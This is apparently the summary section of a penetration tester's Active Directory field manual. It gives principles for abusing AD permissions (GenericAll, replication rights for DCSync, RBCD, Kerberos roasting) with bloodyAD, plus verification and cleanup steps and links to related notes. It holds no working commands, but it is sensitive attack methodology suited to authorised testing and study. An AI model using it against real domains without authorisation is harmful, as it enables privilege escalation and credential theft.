> ## Must Remember
> 
> **1. Enumerate before modifying.**  
> Know the object, its attributes, and your effective permissions.
> 
> **2. Permission determines the attack primitive.**  
> `GenericAll`, `ForceChangePassword`, replication rights, computer-object control, and attribute-write permissions lead to different attack paths.
> 
> **3. MAQ ≠ RBCD.**  
> MAQ can enable computer-account creation; RBCD additionally requires control over the target computer's delegation configuration.
> 
> **4. DCSync is an ACL problem before it is a secretsdump problem.**  
> First establish replication rights, then perform the replication request.
> 
> **5. Kerberos attacks depend on attributes.**  
> SPNs and pre-authentication settings determine different roasting conditions.
> 
> **6. Verification is mandatory.**  
> `Write → Read → Verify → Exploit`.
> 
> **7. Cleanup is part of the methodology.**  
> `Revert → Read → Confirm`.
> 
> **8. Chain your findings.**  
> A low-privileged LDAP permission may become critical when combined with another primitive.

---

# 🔗 Related Topics

- [[🔭 AD-General-Enumeration]]
    
- [[📜 13_ACL_Abuse]]
    
- [[🎫 08_Kerberos]]
    
- [[🤝 14_Delegation]]
    
- [[🔄 20_DCSync]]
    
- [[📜 15_Pass_The_Certificate]]
    
- [[📜 15_ADCS]]
    
- **Impacket toolkit**
    
- [[🛜 NXC]]
    
- [[🩸 12_BloodHound]]
    
- **LAPS**
    
- [[📜 Windows Privilege Escalation Checklist]]
    

---

> [!QUOTE]  
> **Field Manual Principle**
> 
> `Find → Understand → Modify → Verify → Chain → Prove Impact → Clean Up`
> 
> Do not memorize `bloodyAD` commands in isolation. Memorize **the AD relationship that makes the command useful**.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

